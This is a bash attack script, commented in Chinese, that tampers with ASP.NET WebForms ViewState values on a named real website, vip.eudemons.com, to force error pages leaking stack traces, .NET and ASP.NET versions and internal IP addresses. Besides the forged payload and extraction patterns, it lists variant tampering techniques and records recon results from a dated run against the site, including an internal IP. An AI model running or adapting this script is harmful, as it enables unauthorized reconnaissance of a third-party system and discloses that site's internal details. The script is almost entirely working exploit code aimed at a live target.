#!/usr/bin/env bash
# ASP.NET WebForms ViewState 篡改 → 500 YSOD 泄露调用栈/框架版本/服务端所见客户端IP
# 前置：目标为 WebForms 页面、可达、无需任何凭据；只读 GET + 单发 POST。
# 用法: bash aspnet_viewstate_500_ysod_expose.sh [https://TARGET] [/Page/V2/Index.aspx]
set -u
T="${1:-https://vip.eudemons.com}"
P="${2:-/Page/V2/Index.aspx}"
T="${T%/}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
OUT="./vs_500_$$"; mkdir -p "$OUT"

echo '== 0) 指纹头 =='
curl -sS -k -o /dev/null -D - -A "$UA" "$T$P" \
  | grep -iE '^(HTTP/|server:|x-aspnet|x-powered-by|x-aspnetmvc)' || true

echo
echo '== 1) 取合法 ViewState / ViewStateGenerator =='
curl -sS -k -A "$UA" -c "$OUT/ck.txt" "$T$P" -o "$OUT/login.html"
echo "login.html size: $(wc -c < "$OUT/login.html")B"
VS=$(grep -o '__VIEWSTATE[^>]*value="[^"]*"' "$OUT/login.html" | head -1 | sed 's/.*value="//;s/"$//')
VG=$(grep -o '__VIEWSTATEGENERATOR[^>]*value="[^"]*"' "$OUT/login.html" | head -1 | sed 's/.*value="//;s/"$//')
if [ -z "${VS:-}" ]; then
  echo '[!] 页面无 __VIEWSTATE —— 不是 WebForms，改用 MVC 异常触发器（见 kb id=530）'
  exit 1
fi
echo "VIEWSTATE len=${#VS}  GENERATOR=${VG:-<none>}"

# 伪造状态：保留 base64 外形、破坏 MAC
BAD='AAAAwzeWi88Xh6KjBuqm4k/AStM6oiqC50B0MMwg8drpZQa4XqJcZ60IUnfkzmEqMxBWf7cJvYuCnyFbu4evT8SrQyBEEjT1XOdhFqrwgfA='

echo
echo '== 2) POST 伪造 __VIEWSTATE =='
code=$(curl -sS -k -o "$OUT/resp.html" -w '%{http_code}' -D "$OUT/hdr.txt" \
  -A "$UA" -b "$OUT/ck.txt" "$T$P" \
  --data-urlencode "__VIEWSTATE=$BAD" \
  --data-urlencode "__VIEWSTATEGENERATOR=${VG:-}" \
  --data-urlencode "txtUserName=abc" \
  --data-urlencode "txtPassword=def" \
  --data-urlencode "vcode=1234")
echo "HTTP $code  size $(wc -c < "$OUT/resp.html")B"
grep -iE '^(x-aspnet|x-powered-by)' "$OUT/hdr.txt" || true

echo
echo '== 3) 关键回显 =='
grep -aoE 'Validation of viewstate MAC failed|Client IP: [0-9.]+|Port: [0-9]+|Path: [^ ]+|System\.Web\.UI\.ViewStateException[^<]*|ObjectStateFormatter\.Deserialize[^<]*|LoadPageStateFromPersistenceMedium[^<]*|\[HttpException[^]]*\]|Microsoft \.NET Framework 版本:[0-9.]+|ASP\.NET 版本:[0-9.]+' \
  "$OUT/resp.html" | sort -u | head -n 40

echo
echo '判据: HTTP 500 + body 含 "Validation of viewstate MAC failed" + ViewStateException(Client IP/Port/Path)'
echo '      + System.Web.UI.* 调用栈 + "ASP.NET 版本:x.y.z" 即信息泄露成立。'
echo '注意: MAC 校验仍在 => 仅信息泄露，不能做 ViewState 反序列化。'
echo "原始响应: $OUT/resp.html"

# ===========================================================================
# 补充变体（同一知识点，命中不同入口时照抄）：
#   A. 合法 ViewState 尾字节/中段字节 XOR 0x01 后再 POST —— 比整串伪造更稳，
#      多数站只在"结构合法但 MAC 不符"时才走到 ViewStateException。
#   B. 篡改 __EVENTVALIDATION（保留原 __VIEWSTATE）—— 也能触发 500，用于确认
#      页面校验链完整但 customErrors=Off。
#   C. 截断 __VIEWSTATE —— 另一条稳定触发路径。
#   D. 跨目录投递：把 /Page/V2cn/Index.aspx 的 ViewState 提交到 /Page/V2/Index.aspx，
#      若仍 500 且堆栈/Client IP 正常回显，说明两个虚拟目录共用同一应用池/machineKey。
#   E. 多次请求记录 Client IP：恒定内网地址（如 10.x）=> 前置 nginx/LB 到内网应用节点。
# 实测样例（vip.eudemons.com，2026-11-10）：
#   /Page/V2cn/Index.aspx  GET 200/13494B   __VIEWSTATEGENERATOR=0102F93F
#   尾字节篡改 POST      500/9177B  Client IP: 10.182.3.30（恒定）
#   中段篡改 POST        500/9177B
#   截断     POST        500/9081B
#   EVENTVALIDATION 篡改 500/8449B
#   跨目录投递           500/9167B
#   版本：Microsoft .NET Framework 4.0.30319 / ASP.NET 4.8.4494.0
#   栈：ViewStateException.ThrowError(...) +124
#       System.Web.UI.ObjectStateFormatter.Deserialize(String inputString, Purpose purpose) +444
#       System.Web.UI.HiddenFieldPageStatePersister.Load() +255
# 重要：全量 grep 未见 validationKey=/decryptionKey= 实际值 → 仅为信息泄露，不升级。
# ===========================================================================
